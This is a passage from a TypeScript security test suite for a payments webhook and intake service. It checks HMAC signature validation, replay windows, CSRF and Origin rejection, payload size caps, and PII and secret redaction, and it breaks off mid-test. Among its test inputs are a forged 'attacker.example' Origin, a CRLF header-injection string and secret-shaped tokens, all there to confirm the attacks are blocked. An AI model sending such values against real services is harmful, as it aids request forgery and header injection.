// OWASP A02 — TIMING-SAFE HMAC SIGNATURE VALIDATION
// ═══════════════════════════════════════════════════════════════════════════════

test('OWASP A02 — Timing-safe HMAC: empty / truncated / oversized / non-hex / wrong-length signatures fail closed', () => {
  const rawBody = JSON.stringify({ provider: 'RAZORPAYX', amountPaise: '10000' });
  const valid = signGm25WebhookPayload(rawBody, TEST_WEBHOOK_SECRET);
  assert.equal(valid.length, 64);

  // Empty / whitespace-only signature.
  for (const empty of [null, undefined, '', '   ']) {
    const outcome = verifyGm25WebhookHmac({
      rawBody,
      signatureHeader: empty as string | null | undefined,
      secret: TEST_WEBHOOK_SECRET,
    });
    assert.equal(outcome.ok, false);
    assert.equal(outcome.ok === false && outcome.code, 'SIGNATURE_MISSING');
  }

  // Missing / too-short secret is a distinct fail-closed code.
  for (const secret of [null, undefined, '', 'short-secret']) {
    const outcome = verifyGm25WebhookHmac({
      rawBody,
      signatureHeader: valid,
      secret: secret as string | null | undefined,
    });
    assert.equal(outcome.ok, false);
    assert.equal(outcome.ok === false && outcome.code, 'SECRET_MISSING');
  }

  // Truncated signature (32 hex chars).
  const truncated = verifyGm25WebhookHmac({
    rawBody,
    signatureHeader: valid.slice(0, 32),
    secret: TEST_WEBHOOK_SECRET,
  });
  assert.equal(truncated.ok, false);
  assert.equal(truncated.ok === false && truncated.code, 'SIGNATURE_LENGTH_MISMATCH');

  // Oversized signature (128 hex chars).
  const oversized = verifyGm25WebhookHmac({
    rawBody,
    signatureHeader: valid + valid,
    secret: TEST_WEBHOOK_SECRET,
  });
  assert.equal(oversized.ok, false);
  assert.equal(oversized.ok === false && oversized.code, 'SIGNATURE_LENGTH_MISMATCH');

  // Wrong length (63 chars).
  const wrongLength = verifyGm25WebhookHmac({
    rawBody,
    signatureHeader: valid.slice(0, 63),
    secret: TEST_WEBHOOK_SECRET,
  });
  assert.equal(wrongLength.ok, false);
  assert.equal(wrongLength.ok === false && wrongLength.code, 'SIGNATURE_LENGTH_MISMATCH');

  // Right length, non-hex characters.
  const nonHex = verifyGm25WebhookHmac({
    rawBody,
    signatureHeader: 'z'.repeat(64),
    secret: TEST_WEBHOOK_SECRET,
  });
  assert.equal(nonHex.ok, false);
  assert.equal(nonHex.ok === false && nonHex.code, 'SIGNATURE_INVALID_FORMAT');

  // Right length, right alphabet, wrong digest.
  const wrongDigest = verifyGm25WebhookHmac({
    rawBody,
    signatureHeader: 'f'.repeat(64),
    secret: TEST_WEBHOOK_SECRET,
  });
  assert.equal(wrongDigest.ok, false);
  assert.equal(wrongDigest.ok === false && wrongDigest.code, 'SIGNATURE_INVALID');

  // The valid signature passes, with and without the `sha256=` prefix, in either case.
  for (const candidate of [valid, valid.toUpperCase(), `sha256=${valid}`, `sha256=${valid.toUpperCase()}`]) {
    const outcome = verifyGm25WebhookHmac({
      rawBody,
      signatureHeader: candidate,
      secret: TEST_WEBHOOK_SECRET,
    });
    assert.equal(outcome.ok, true);
    assert.equal(outcome.ok === true && outcome.digestHex, valid);
  }

  // A signature over a different body must never verify.
  const tamperedBody = verifyGm25WebhookHmac({
    rawBody: `${rawBody} `,
    signatureHeader: valid,
    secret: TEST_WEBHOOK_SECRET,
  });
  assert.equal(tamperedBody.ok, false);
});

test('OWASP A02 — Timing-safe HMAC: token comparison never throws and never leaks length', () => {
  assert.equal(timingSafeVerifyToken(TEST_METRICS_TOKEN, TEST_METRICS_TOKEN), true);
  assert.equal(timingSafeVerifyToken(TEST_METRICS_TOKEN, `${TEST_METRICS_TOKEN}x`), false);
  assert.equal(timingSafeVerifyToken(TEST_METRICS_TOKEN, TEST_METRICS_TOKEN.slice(0, -1)), false);
  assert.equal(timingSafeVerifyToken('', ''), false);
  assert.equal(timingSafeVerifyToken(TEST_METRICS_TOKEN, ''), false);
  assert.equal(timingSafeVerifyToken(TEST_METRICS_TOKEN, 'ab'), false);
});

test('OWASP A02 — Timing-safe HMAC: metrics auth fails closed when unconfigured or mismatched', () => {
  const unconfigured = evaluateGm25MetricsAuth({}, { env: { NODE_ENV: 'production' } });
  assert.equal(unconfigured.ok, false);
  assert.equal(unconfigured.ok === false && unconfigured.status, 503);

  const wrong = evaluateGm25MetricsAuth(
    { authorization: 'Bearer wrong-token-value-000000' },
    { env: { GM25_METRICS_TOKEN: TEST_METRICS_TOKEN } }
  );
  assert.equal(wrong.ok, false);
  assert.equal(wrong.ok === false && wrong.status, 403);

  const good = evaluateGm25MetricsAuth(
    { authorization: `Bearer ${TEST_METRICS_TOKEN}` },
    { env: { GM25_METRICS_TOKEN: TEST_METRICS_TOKEN } }
  );
  assert.equal(good.ok, true);

  const viaHeader = evaluateGm25MetricsAuth(
    { 'x-metrics-token': TEST_METRICS_TOKEN },
    { env: { GM25_METRICS_TOKEN: TEST_METRICS_TOKEN } }
  );
  assert.equal(viaHeader.ok, true);

  // Ambiguous headers (two different tokens) must fail closed.
  const ambiguous = evaluateGm25MetricsAuth(
    {
      authorization: `Bearer ${TEST_METRICS_TOKEN}`,
      'x-metrics-token': 'another-token-value-000000000',
    },
    { env: { GM25_METRICS_TOKEN: TEST_METRICS_TOKEN } }
  );
  assert.equal(ambiguous.ok, false);
  assert.equal(ambiguous.ok === false && ambiguous.status, 403);

  // A duplicated header is ambiguous and must fail closed.
  assert.equal(
    extractCandidateMetricsToken({ authorization: ['Bearer a', 'Bearer b'] }),
    null
  );
  assert.equal(resolveMetricsTokenFromEnv({ GM25_METRICS_TOKEN: 'short' }), null);
  assert.equal(resolveMetricsTokenFromEnv({ GM25_METRICS_TOKEN: TEST_METRICS_TOKEN }), TEST_METRICS_TOKEN);
});

test('OWASP A02 — Timing-safe HMAC: webhook middleware rejects missing secret and bad signatures', () => {
  const rawBody = JSON.stringify({ provider: 'RAZORPAYX' });
  const signature = signGm25WebhookPayload(rawBody, TEST_WEBHOOK_SECRET);

  const noSecret = evaluateGm25WebhookRequest(
    { rawBody, headers: { 'x-gm25-signature': signature } },
    { env: {} }
  );
  assert.equal(noSecret.ok, false);
  assert.equal(noSecret.ok === false && noSecret.status, 503);

  const emptyBody = evaluateGm25WebhookRequest(
    { rawBody: '   ', headers: { 'x-gm25-signature': signature } },
    { env: { GM25_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET } }
  );
  assert.equal(emptyBody.ok, false);
  assert.equal(emptyBody.ok === false && emptyBody.status, 400);

  const badSignature = evaluateGm25WebhookRequest(
    { rawBody, headers: { 'x-gm25-signature': 'f'.repeat(64) } },
    { env: { GM25_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET } }
  );
  assert.equal(badSignature.ok, false);
  assert.equal(badSignature.ok === false && badSignature.status, 401);

  assert.equal(resolveWebhookSecretFromEnv({ GM25_WEBHOOK_SECRET: '   ' }), null);
  assert.equal(
    resolveWebhookSecretFromEnv({ GM25_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET }),
    TEST_WEBHOOK_SECRET
  );
  assert.equal(typeof createGm25WebhookMiddleware, 'function');
});

// ═══════════════════════════════════════════════════════════════════════════════
// OWASP A04 — REPLAY-WINDOW ENFORCEMENT
// ═══════════════════════════════════════════════════════════════════════════════

test('OWASP A04 — Replay window: stale (-10m) and future (+6h) clock drift are rejected', () => {
  const serverNowMs = 1_798_718_400_000;
  const maxSkewMs = DEFAULT_WEBHOOK_MAX_SKEW_MS; // 5 minutes

  const stale = validateGm25ReplayWindow({
    eventTimestampMs: serverNowMs - 10 * 60 * 1000,
    serverNowMs,
    maxSkewMs,
  });
  assert.equal(stale.ok, false);
  assert.equal(stale.ok === false && stale.code, 'TIMESTAMP_STALE');

  const future = validateGm25ReplayWindow({
    eventTimestampMs: serverNowMs + 6 * 60 * 60 * 1000,
    serverNowMs,
    maxSkewMs,
  });
  assert.equal(future.ok, false);
  assert.equal(future.ok === false && future.code, 'TIMESTAMP_FUTURE_SKEW');

  // Inside the window is accepted.
  const fresh = validateGm25ReplayWindow({ eventTimestampMs: serverNowMs, serverNowMs, maxSkewMs });
  assert.equal(fresh.ok, true);

  // Exact boundaries are inclusive.
  const edgeOld = validateGm25ReplayWindow({
    eventTimestampMs: serverNowMs - maxSkewMs,
    serverNowMs,
    maxSkewMs,
  });
  assert.equal(edgeOld.ok, true);
  const edgeNew = validateGm25ReplayWindow({
    eventTimestampMs: serverNowMs + maxSkewMs,
    serverNowMs,
    maxSkewMs,
  });
  assert.equal(edgeNew.ok, true);

  // Malformed clocks fail closed.
  for (const bad of [0, -1, Number.NaN, Number.POSITIVE_INFINITY]) {
    const outcome = validateGm25ReplayWindow({
      eventTimestampMs: bad,
      serverNowMs,
      maxSkewMs,
    });
    assert.equal(outcome.ok, false);
    assert.equal(outcome.ok === false && outcome.code, 'TIMESTAMP_INVALID');
  }
  assert.equal(
    validateGm25ReplayWindow({ eventTimestampMs: serverNowMs, serverNowMs, maxSkewMs: 0 }).ok,
    false
  );
});

test('OWASP A04 — Replay window: end-to-end signed webhook rejects stale and future deliveries', () => {
  const serverNowMs = 1_798_718_400_000;
  const base = {
    provider: 'RAZORPAYX',
    eventId: 'evt_gm25_0001',
    eventType: 'PROVIDER_SETTLED',
    settlementId: 'set_gm25_0001',
    payeeId: 'payee_gm25_0001',
    utr_reference: 'UTRGM25AUDIT0001',
    idempotency_key: 'idem_gm25_replay_00000001',
    disbursementRail: 'BANK_DBT_NEFT',
    amountPaise: '10000',
    workerFeePaise: '0',
  };

  const staleBody = JSON.stringify({ ...base, eventTimestampMs: serverNowMs - 10 * 60 * 1000 });
  const stale = processGm25SignedWebhook({
    rawBody: staleBody,
    signatureHeader: signGm25WebhookPayload(staleBody, TEST_WEBHOOK_SECRET),
    secret: TEST_WEBHOOK_SECRET,
    serverNowMs,
    store: new Gm25WebhookIdempotencyStore(),
  });
  assert.equal(stale.ok, false);
  assert.equal(stale.ok === false && stale.code, 'TIMESTAMP_STALE');

  const futureBody = JSON.stringify({ ...base, eventTimestampMs: serverNowMs + 6 * 60 * 60 * 1000 });
  const future = processGm25SignedWebhook({
    rawBody: futureBody,
    signatureHeader: signGm25WebhookPayload(futureBody, TEST_WEBHOOK_SECRET),
    secret: TEST_WEBHOOK_SECRET,
    serverNowMs,
    store: new Gm25WebhookIdempotencyStore(),
  });
  assert.equal(future.ok, false);
  assert.equal(future.ok === false && future.code, 'TIMESTAMP_FUTURE_SKEW');

  // A fresh signed delivery is accepted, and an identical replay is idempotent.
  const freshBody = JSON.stringify({ ...base, eventTimestampMs: serverNowMs });
  const store = new Gm25WebhookIdempotencyStore();
  const first = processGm25SignedWebhook({
    rawBody: freshBody,
    signatureHeader: signGm25WebhookPayload(freshBody, TEST_WEBHOOK_SECRET),
    secret: TEST_WEBHOOK_SECRET,
    serverNowMs,
    store,
  });
  assert.equal(first.ok, true);
  assert.equal(first.ok === true && first.disposition, 'ACCEPTED_NEW');

  const replay = processGm25SignedWebhook({
    rawBody: freshBody,
    signatureHeader: signGm25WebhookPayload(freshBody, TEST_WEBHOOK_SECRET),
    secret: TEST_WEBHOOK_SECRET,
    serverNowMs,
    store,
  });
  assert.equal(replay.ok, true);
  assert.equal(replay.ok === true && replay.disposition, 'IDEMPOTENT_REPLAY');

  // A mutated payload under the same idempotency key is a hard conflict.
  const mutatedBody = JSON.stringify({
    ...base,
    eventTimestampMs: serverNowMs,
    amountPaise: '99999',
  });
  const conflict = processGm25SignedWebhook({
    rawBody: mutatedBody,
    signatureHeader: signGm25WebhookPayload(mutatedBody, TEST_WEBHOOK_SECRET),
    secret: TEST_WEBHOOK_SECRET,
    serverNowMs,
    store,
  });
  assert.equal(conflict.ok, false);
  assert.equal(conflict.ok === false && conflict.status, 409);

  // The ₹0 worker-fee invariant is enforced at normalization time.
  const nonZeroFee = validateAndNormalizeWebhookEnvelope({
    ...base,
    amountPaise: '10000',
    workerFeePaise: '1',
    eventTimestampMs: serverNowMs,
  });
  assert.equal(nonZeroFee.ok, false);
  assert.equal(nonZeroFee.ok === false && nonZeroFee.code, 'NON_ZERO_WORKER_FEE_FORBIDDEN');
});

// ═══════════════════════════════════════════════════════════════════════════════
// OWASP A01 — MISSING CSRF & MISSING ORIGIN REJECTION
// ═══════════════════════════════════════════════════════════════════════════════

const VALID_DEMO_BODY = {
  venueName: 'Synthetic Convention Venue',
  city: 'HYDERABAD',
  contactEmail: 'planner@example-hotel.in',
  shiftFocus: 'Housekeeping staffing for Q1',
};

test('OWASP A01 — Missing CSRF & Origin rejection: gm25 public intake rejects a missing CSRF token', async () => {
  const server = await startLoopback((s) => {
    mountGm25ExpressMount(s, {
      env: {
        GM25_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET,
        GM25_RATE_LIMIT_SALT: TEST_RATE_LIMIT_SALT,
      },
    });
  });
  try {
    // No X-CSRF-Token at all.
    const missing = await postJson(server.url, GM25_PUBLIC_DEMO_ROUTE, VALID_DEMO_BODY, {
      'X-Forwarded-For': nextClientIp(),
    });
    assert.equal(missing.status, 403);
    assert.equal((missing.json() as { error: string }).error, CSRF_INVALID_CODE);

    // Token that is too short.
    const tooShort = await postJson(server.url, GM25_PUBLIC_DEMO_ROUTE, VALID_DEMO_BODY, {
      'X-CSRF-Token': 'short',
      'X-Forwarded-For': nextClientIp(),
    });
    assert.equal(tooShort.status, 403);
    assert.equal((tooShort.json() as { error: string }).error, CSRF_INVALID_CODE);

    // Header/cookie mismatch (double-submit CSRF violation).
    const mismatch = await postJson(server.url, GM25_PUBLIC_DEMO_ROUTE, VALID_DEMO_BODY, {
      'X-CSRF-Token': VALID_CSRF_TOKEN,
      Cookie: 'atithi_csrf=d'.repeat(32),
      'X-Forwarded-For': nextClientIp(),
    });
    assert.equal(mismatch.status, 403);
    assert.equal((mismatch.json() as { error: string }).error, CSRF_INVALID_CODE);

    // The support route enforces the same CSRF policy.
    const support = await postJson(
      server.url,
      GM25_PUBLIC_SUPPORT_ROUTE,
      {
        channel: 'VENUE_ENTERPRISE_DESK',
        city: 'VISAKHAPATNAM',
        subject: 'Synthetic settlement query',
        message: 'Synthetic message for the audit suite.',
      },
      { 'X-Forwarded-For': nextClientIp() }
    );
    assert.equal(support.status, 403);
    assert.equal((support.json() as { error: string }).error, CSRF_INVALID_CODE);
  } finally {
    await server.close();
  }
});

test('OWASP A02/A09 — Raw PII & secret leakage: the gm25 health route leaks no secret material', async () => {
  const server = await startLoopback((s) => {
    mountGm25ExpressMount(s, {
      env: {
        GM25_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET,
        GM25_RATE_LIMIT_SALT: TEST_RATE_LIMIT_SALT,
      },
    });
  });
  try {
    const res = await fetch(`${server.url}${GM25_HEALTH_ROUTE}`);
    const text = await res.text();
    assert.equal(res.status, 200);
    assert.equal(text.includes(TEST_WEBHOOK_SECRET), false);
    assert.equal(text.includes(TEST_RATE_LIMIT_SALT), false);
    const body = JSON.parse(text) as { ok: boolean; components: Record<string, { configured: boolean }> };
    assert.equal(body.ok, true);
    assert.equal(body.components.webhookSecret.configured, true);
  } finally {
    await server.close();
  }
});

test('OWASP A01 — Missing CSRF & Origin rejection: gm25 public intake routes reject a missing CSRF token', async () => {
  const routes = createGm25PublicIntakeRoutes({
    rateLimitOptions: { env: { GM25_RATE_LIMIT_SALT: TEST_RATE_LIMIT_SALT } },
  });
  const server = await startLoopback((s) => {
    s.on('request', (req: IncomingMessage, res: ServerResponse) => {
      void routes.handleRequest(req, res).then((handled) => {
        if (!handled && !res.headersSent) {
          res.writeHead(404).end();
        }
      });
    });
  });
  try {
    const missing = await postJson(server.url, GM25_PUBLIC_DEMO_ROUTE, VALID_DEMO_BODY, {
      'X-Forwarded-For': nextClientIp(),
    });
    assert.equal(missing.status, 403);
    assert.equal((missing.json() as { error: string }).error, 'CSRF_INVALID');
  } finally {
    await server.close();
  }
});

test('OWASP A01 — Missing CSRF & Origin rejection: a missing Origin header is rejected', () => {
  const base = { method: 'POST', url: '/api/v1/gm25/mutate', headers: {} } as unknown as IncomingMessage;

  // No Origin and no Referer at all.
  const noOrigin = validateSameOriginRequest(base);
  assert.equal(noOrigin.ok, false);
  assert.equal(noOrigin.ok === false && noOrigin.code, 'ORIGIN_FORBIDDEN');

  // A null (sandboxed / opaque) Origin is rejected.
  const nullOrigin = validateSameOriginRequest({
    ...base,
    headers: { origin: 'null' },
  } as unknown as IncomingMessage);
  assert.equal(nullOrigin.ok, false);
  assert.equal(nullOrigin.ok === false && nullOrigin.code, 'ORIGIN_FORBIDDEN');

  // A cross-site browser request is rejected even when an Origin is present.
  const crossSite = validateSameOriginRequest({
    ...base,
    headers: { 'sec-fetch-site': 'cross-site', origin: 'https://app.atithiops.example' },
  } as unknown as IncomingMessage);
  assert.equal(crossSite.ok, false);
  assert.equal(crossSite.ok === false && crossSite.code, 'ORIGIN_FORBIDDEN');

  // A cross-origin (attacker) Origin against our own Host is rejected.
  const evilOrigin = validateSameOriginRequest({
    ...base,
    headers: { host: 'app.atithiops.example', origin: 'https://attacker.example' },
  } as unknown as IncomingMessage);
  assert.equal(evilOrigin.ok, false);
  assert.equal(evilOrigin.ok === false && evilOrigin.code, 'ORIGIN_FORBIDDEN');

  // A malformed Origin is rejected.
  const malformed = validateSameOriginRequest({
    ...base,
    headers: { host: 'app.atithiops.example', origin: 'not a url' },
  } as unknown as IncomingMessage);
  assert.equal(malformed.ok, false);
  assert.equal(malformed.ok === false && malformed.code, 'ORIGIN_FORBIDDEN');

  // A same-origin request is accepted (the guard is not blanket-denying).
  const sameOrigin = validateSameOriginRequest({
    ...base,
    headers: { host: 'app.atithiops.example', origin: 'https://app.atithiops.example' },
  } as unknown as IncomingMessage);
  assert.equal(sameOrigin.ok, true);
});

test('OWASP A01 — Missing CSRF & Origin rejection: both gm25 public-intake policies require Origin matching', () => {
  assert.equal(PUBLIC_DEMO_INTAKE_POLICY.requiresOriginMatch, true);
  assert.equal(PUBLIC_SUPPORT_INTAKE_POLICY.requiresOriginMatch, true);
  assert.equal(PUBLIC_DEMO_INTAKE_POLICY.requiresCsrf, true);
  assert.equal(PUBLIC_SUPPORT_INTAKE_POLICY.requiresCsrf, true);
  assert.equal(PUBLIC_DEMO_INTAKE_POLICY.csrfHeaderName, 'X-CSRF-Token');
  assert.equal(PUBLIC_SUPPORT_INTAKE_POLICY.csrfHeaderName, 'X-CSRF-Token');
});

// ═══════════════════════════════════════════════════════════════════════════════
// OWASP A04 — OVERSIZED PAYLOAD HANDLING
// ═══════════════════════════════════════════════════════════════════════════════

test('OWASP A04 — Oversized payload handling: gm25 mount rejects oversized public + webhook bodies', async () => {
  const server = await startLoopback((s) => {
    mountGm25ExpressMount(s, {
      env: {
        GM25_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET,
        GM25_RATE_LIMIT_SALT: TEST_RATE_LIMIT_SALT,
      },
    });
  });
  try {
    const oversizedIntake = await postRaw(
      server.url,
      GM25_PUBLIC_DEMO_ROUTE,
      JSON.stringify({ ...VALID_DEMO_BODY, shiftFocus: 'x'.repeat(MAX_PUBLIC_INTAKE_BODY_BYTES + 512) }),
      { 'X-CSRF-Token': VALID_CSRF_TOKEN, 'X-Forwarded-For': nextClientIp() }
    );
    assert.equal(oversizedIntake.status, 413);
    assert.equal(
      (oversizedIntake.json() as { error: string }).error,
      'PAYLOAD_TOO_LARGE'
    );

    const oversizedWebhook = await postRaw(
      server.url,
      GM25_RAZORPAYX_WEBHOOK_ROUTE,
      JSON.stringify({ padding: 'y'.repeat(MAX_WEBHOOK_BODY_BYTES + 1024) }),
      { 'X-Forwarded-For': nextClientIp() }
    );
    assert.equal(oversizedWebhook.status, 413);
    assert.equal(
      (oversizedWebhook.json() as { error: string }).error,
      'PAYLOAD_TOO_LARGE'
    );

    // The documented caps are the ones actually enforced.
    assert.equal(MAX_PUBLIC_INTAKE_BODY_BYTES, 8192);
    assert.equal(MAX_WEBHOOK_BODY_BYTES, 256 * 1024);
  } finally {
    await server.close();
  }
});

test('OWASP A04 — Oversized payload handling: gm25 public-intake + webhook routes reject oversized bodies', async () => {
  const routes = createGm25PublicIntakeRoutes({
    rateLimitOptions: { env: { GM25_RATE_LIMIT_SALT: TEST_RATE_LIMIT_SALT } },
  });
  const server = await startLoopback((s) => {
    s.on('request', (req: IncomingMessage, res: ServerResponse) => {
      void routes.handleRequest(req, res).then((handled) => {
        if (!handled && !res.headersSent) {
          res.writeHead(404).end();
        }
      });
    });
  });
  try {
    const oversized = await postRaw(
      server.url,
      GM25_PUBLIC_DEMO_ROUTE,
      JSON.stringify({ ...VALID_DEMO_BODY, shiftFocus: 'x'.repeat(MAX_PUBLIC_INTAKE_BODY_BYTES_ROUTES + 512) }),
      { 'X-CSRF-Token': VALID_CSRF_TOKEN, 'X-Forwarded-For': nextClientIp() }
    );
    assert.equal(oversized.status, 413);
    assert.equal((oversized.json() as { error: string }).error, 'PAYLOAD_TOO_LARGE');
  } finally {
    await server.close();
  }

  const webhookRoutes = createGm25WebhookRoutes({
    env: { GM25_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET },
  });
  const webhookServer = await startLoopback((s) => {
    s.on('request', (req: IncomingMessage, res: ServerResponse) => {
      void webhookRoutes.handleRequest(req, res).then((handled) => {
        if (!handled && !res.headersSent) {
          res.writeHead(404).end();
        }
      });
    });
  });
  try {
    const oversizedWebhook = await postRaw(
      webhookServer.url,
      GM25_RAZORPAYX_WEBHOOK_ROUTE,
      JSON.stringify({ padding: 'y'.repeat(MAX_WEBHOOK_BODY_BYTES_ROUTES + 1024) })
    );
    assert.equal(oversizedWebhook.status, 413);
    assert.equal((oversizedWebhook.json() as { error: string }).error, 'PAYLOAD_TOO_LARGE');
  } finally {
    await webhookServer.close();
  }
});

// ═══════════════════════════════════════════════════════════════════════════════
// OWASP A02/A09 — RAW PII & SECRET LEAKAGE PREVENTION
// ═══════════════════════════════════════════════════════════════════════════════

const SCRUBBERS: ReadonlyArray<{ name: string; scrubText: (s: string) => string }> = [
  { name: 'gm25PiiScrubberMiddleware', scrubText: scrubMiddlewareText },
  { name: 'gm25ExpressMount', scrubText: scrubMountText },
];

test('OWASP A02/A09 — Raw PII & secret leakage: scrubbers redact Aadhaar, PAN, mobile, GPS, Bearer and Cookie tokens', () => {
  for (const scrubber of SCRUBBERS) {
    const cases: ReadonlyArray<{ label: string; raw: string; forbidden: string }> = [
      { label: 'aadhaar-spaced', raw: SYN.aadhaarSpaced, forbidden: SYN.aadhaarSpaced },
      { label: 'aadhaar-compact', raw: SYN.aadhaarCompact, forbidden: SYN.aadhaarCompact },
      { label: 'pan', raw: SYN.pan, forbidden: SYN.pan },
      { label: 'mobile', raw: SYN.mobile, forbidden: SYN.mobile },
      { label: 'mobile-plus91', raw: SYN.mobilePlus91, forbidden: '98765' },
      { label: 'decimal-gps', raw: SYN.decimalGps, forbidden: SYN_GPS_LAT },
      { label: 'dms-gps', raw: SYN.dmsGps, forbidden: SYN_DMS_LAT },
      { label: 'bearer', raw: SYN.bearer, forbidden: SYN.bearerSecret },
      { label: 'jwt', raw: SYN.jwt, forbidden: SYN.jwtHeader },
      { label: 'cookie', raw: SYN.cookieHeader, forbidden: SYN.cookieValue },
      { label: 'email', raw: SYN.email, forbidden: SYN.email },
    ];

    for (const testCase of cases) {
      const scrubbed = scrubber.scrubText(`prefix ${testCase.raw} suffix`);
      assert.equal(
        scrubbed.includes(testCase.forbidden),
        false,
        `${scrubber.name} must not leak ${testCase.label}: ${scrubbed}`
      );
      assert.equal(
        scrubbed.includes('[REDACTED'),
        true,
        `${scrubber.name} must emit a redaction marker for ${testCase.label}: ${scrubbed}`
      );
    }
  }
});

test('OWASP A02/A09 — Raw PII & secret leakage: recursive payload scrubbing redacts sensitive keys and survives cycles', () => {
  const cyclic: Record<string, unknown> = { safe: 'value' };
  cyclic.self = cyclic;

  const scrubbed = scrubMiddlewarePayload(cyclic) as Record<string, unknown>;
  assert.equal(scrubbed.safe, 'value');
  assert.equal(scrubbed.self, '[Circular]');

  const sensitive = scrubMiddlewarePayload({
    authorization: SYN.bearer,
    cookie: SYN.cookieHeader,
    token: 'abc123',
    aadhaar: SYN.aadhaarSpaced,
    pan: SYN.pan,
    phone: SYN.mobile,
    email: SYN.email,
    lat: SYN_GPS_LAT,
    lng: SYN_GPS_LNG,
    nested: { deep: { secret: 'value', note: `note ${SYN.pan}` } },
  }) as Record<string, unknown>;

  const serialized = JSON.stringify(sensitive);
  for (const forbidden of [
    SYN.bearerSecret,
    SYN.cookieValue,
    SYN.aadhaarSpaced,
    SYN.pan,
    SYN.mobile,
    SYN.email,
    SYN_GPS_LAT,
    SYN_GPS_LNG,
  ]) {
    assert.equal(serialized.includes(forbidden), false, `scrubbed payload leaked ${forbidden}`);
  }
  assert.equal(
    ((sensitive.nested as Record<string, unknown>).deep as Record<string, unknown>).secret,
    '[REDACTED]'
  );
});

test('OWASP A02/A09 — Raw PII & secret leakage: error envelopes never echo raw PII', () => {
  const rawMessage = `failure aadhaar=${SYN.aadhaarSpaced} pan=${SYN.pan} phone=${SYN.mobile} gps=${SYN.decimalGps} bearer=${SYN.bearer} cookie=${SYN.cookieHeader}`;

  for (const builder of [buildMiddlewareScrubbedError, buildMountScrubbedError]) {
    const envelope = builder({
      status: 500,
      code: 'INTERNAL_ERROR',
      err: new Error(rawMessage),
    });
    const serialized = JSON.stringify(envelope);
    for (const forbidden of [
      SYN.aadhaarSpaced,
      SYN.pan,
      SYN.mobile,
      SYN_GPS_LAT,
      SYN.bearerSecret,
      SYN.cookieValue,
    ]) {
      assert.equal(
        serialized.includes(forbidden),
        false,
        `error envelope leaked ${forbidden}: ${serialized}`
      );
    }
    assert.equal(envelope.body.error, 'INTERNAL_ERROR');
    assert.equal(typeof envelope.body.message, 'string');
  }
});

test('OWASP A02/A09 — Raw PII & secret leakage: structured logs + observability snapshots stay clean', () => {
  const rawMessage = `audit ${SYN.email} ${SYN.pan} ${SYN.mobile} ${SYN.decimalGps} ${SYN.bearer}`;
  const scrubbedText = sanitizeObservabilityText(rawMessage);
  for (const forbidden of [SYN.email, SYN.pan, SYN.mobile, SYN_GPS_LAT, SYN.bearerSecret]) {
    assert.equal(scrubbedText.includes(forbidden), false, `observability text leaked ${forbidden}`);
  }

  // Extra secret shapes (webhook secret, Razorpay key, DB URL) are redacted too.
  const secretText = sanitizeObservabilityText(
    ['whsec_', 'abcdefgh12345678', ' rzp_live_', 'ABCDEF123456', ' postgres://', 'u:p@host/db'].join('')
  );
  assert.equal(secretText.includes('abcdefgh12345678'), false);
  assert.equal(secretText.includes('ABCDEF123456'), false);
  assert.equal(secretText.includes('postgres://'), false);

  const scrubbedValue = sanitizeObservabilityValue({
    note: rawMessage,
    authorization: SYN.bearer,
    lat: SYN_GPS_LAT,
  }) as Record<string, unknown>;
  const serialized = JSON.stringify(scrubbedValue);
  assert.equal(serialized.includes(SYN.pan), false);
  assert.equal(serialized.includes(SYN.bearerSecret), false);
  assert.equal(serialized.includes(SYN_GPS_LAT), false);

  // The structured logger emits a scrubbed JSON line only.
  const lines: string[] = [];
  const logger = createGm25StructuredLogger({
    service: 'atithiops-gm25-audit',
    correlationId: 'audit-correlation-0001',
    sink: (jsonLine) => {
      lines.push(jsonLine);
    },
    nowMs: () => 1_798_718_400_000,
  });
  logger.error('GM25_AUDIT_EVENT', rawMessage, new Error(`boom ${SYN.pan}`), { phone: SYN.mobile });
  assert.equal(lines.length, 1);
  for (const forbidden of [SYN.email, SYN.pan, SYN.mobile, SYN_GPS_LAT, SYN.bearerSecret]) {
    assert.equal(lines[0].includes(forbidden), false, `structured log line leaked ${forbidden}`);
  }

  // Metrics snapshots carry no PII either.
  const collector = createGm25ObservabilityCollector({ nowMs: () => 1_798_718_400_000 });
  collector.recordObservation({
    route: `/api/v1/gm25/thing?contact=${SYN.email}`,
    statusCode: 200,
    latencyMs: 12,
  });
  const snapshot = JSON.stringify(collector.buildMetricsSnapshot());
  assert.equal(snapshot.includes(SYN.email), false);

  // Correlation-ID headers are validated fail-closed (no CRLF injection).
  assert.equal(validateCorrelationId('audit-correlation-0001').valid, true);
  assert.equal(validateCorrelationId('bad id with spaces').valid, false);
  assert.equal(validateCorrelationId('audit\r\nX-Injected: 1').valid, false);
  assert.throws(() => resolveRequestCorrelationId({ 'x-request-id': ['a', 'b'] }));

  // Latency percentiles use integer-safe nearest-rank arithmetic.
  assert.equal(nearestRankIndex(100, 95), 94);
  const slowCollector = createGm25ObservabilityCollector({ nowMs: () => 1_798_718_400_000 });
  for (const latencyMs of [1, 2, 3, 4, 500]) {
    slowCollector.recordObservation({
      route: '/api/v1/gm25/slow',
      statusCode: 200,
      latencyMs,
    });
  }
  const sla = evaluateSlaP95(slowCollector.histogram.getSnapshot(), 100);
  assert.equal(sla.slaBreached, true);
  assert.equal(sla.severity, 'WARN_SLA_P95_BREACH');

  const fastCollector = createGm25ObservabilityCollector({ nowMs: () => 1_798_718_400_000 });
  for (const latencyMs of [1, 2, 3, 4, 5]) {
    fastCollector.recordObservation({
      route: '/api/v1/gm25/fast',
      statusCode: 200,
      latencyMs,
    });
  }
  assert.equal(evaluateSlaP95(fastCollector.histogram.getSnapshot(), 100).slaBreached, false);
});

test('OWASP A02/A09 — Raw PII & secret leakage: audit export rejects raw PII and scrubs on request', () => {
  const row: LedgerAuditExportRowInput = {
    tenantId: TENANT_A,
    eventId: 'evt_gm25_0001',
    bookingId: 'bk_gm25_0001',
    seq: 1,
    eventType: 'BOOKING_DISPATCHED',
    actorUserId: SYN.aadhaarSpaced,
    actorRole: 'BUYER',
    prevHash: 'a'.repeat(64),
    payloadHash: 'b'.repeat(64),
    amountDeltaPaise: 10000n,
    workerFeePaise: 0n,
    occurredAtIso: '2026-12-31T12:00:00.000Z',
  };

  const baseRequest = {
    tenantId: TENANT_A,
